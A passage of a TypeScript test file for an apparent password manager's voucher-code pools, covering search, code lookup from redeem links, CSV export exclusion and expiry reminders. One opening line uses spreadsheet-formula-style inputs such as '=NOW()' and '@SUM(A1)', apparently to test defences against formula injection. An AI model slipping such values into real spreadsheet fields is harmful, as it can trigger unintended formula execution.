    expect(given("=1+1", "=1+1", "=1+1", "=1+1")).toEqual(["-A1b2", "=NOW()", "@SUM(A1)", "AAA111"]);
  });

  it("is found by the people who have its codes", () => {
    const { v, id } = filled(many(3).map((c) => ({ code: c })));
    giveCodes(v, id, ["Ana Pop", "dan@mail.ro"], NOW);
    const items = V.viewItems(v, NOW);
    for (const query of ["ana pop", "dan@mail", "coduri", "codes", "voucher"]) expect(searchItems(items, query)).toHaveLength(1);
    expect(searchItems(items, "zzz")).toHaveLength(0);
  });

  it("is found by one of its codes, or by the link with the code", () => {
    const { v, id } = filled(many(3).map((c) => ({ code: c })), { link: apple("{code}"), message: "Here: {link}" });
    const [given] = giveCodes(v, id, ["Ana Pop"], NOW);
    const expected = [{ pool: { id, title: "Harbor app, 1 month free", link: apple("{code}"), message: "Here: {link}" }, code: given }];
    for (const text of [given!.code, given!.code.toLowerCase(), ` ${given!.code}\n`, given!.code.slice(2, 14), apple(given!.code), `https://example.com/gift/${given!.code}/`, `https://example.com/?code=${given!.code}&utm_source=mail#top`]) expect(findCodes(v, text)).toEqual(expected);
    for (const text of ["", given!.code.slice(0, 4), code(99), "Ana Pop", "https://apps.apple.com/redeem"]) expect(findCodes(v, text)).toEqual([]);
    changeCodes(v, id, [given!.code], { free: true, off: true }, NOW + 1);
    expect(findCodes(v, given!.code)).toEqual([]);
    const other = viewAll(v.items[id]!, NOW)[0]!.code;
    expect(findCodes(v, other)).toHaveLength(1);
    V.trashItem(v, id);
    expect(findCodes(v, other)).toEqual([]);
  });

  it("stays out of the file for other password managers", () => {
    const { v } = filled(many(3).map((c) => ({ code: c })));
    V.saveItem(v, login());
    expect(toCsv(v).trim().split("\r\n")).toHaveLength(2);
    expect(toCsv(v)).not.toContain("Harbor");
  });
});

describe("the date of a pool", () => {
  it("reaches the reminders and the badge without a word about the codes", async () => {
    const { engine, store } = device();
    await engine.create(MASTER);
    const { id } = await engine.addCodes({ kind: "codes", title: "Harbor app" }, [{ code: "SECRETCODE1", expires: addDays(5) }, { code: "SECRETCODE2", expires: addDays(60) }]);
    expect(await store.get("wasting")).toEqual([[addDays(5), addDays(60)]]);
    expect((await engine.snapshot()).due).toBe(1);
    await engine.giveCodes(id, ["Anastasia"]);
    expect(await store.get("wasting")).toEqual([[addDays(60)]]);
    expect((await engine.snapshot()).due).toBe(0);
    expect(JSON.stringify([...store.data])).not.toMatch(/SECRETCODE|Anastasia|Harbor/);
    expect(await engine.findCodes("secretcode1")).toMatchObject([{ pool: { id }, code: { to: "Anastasia" } }]);
    await engine.lock();
    await expect(engine.findCodes("secretcode1")).rejects.toThrow();
    await engine.unlock(MASTER);
    await expect(engine.addCodes({ kind: "codes" }, [{ code: "SECRETCODE1" }], id)).rejects.toThrow("in CTRL already");
  });
});
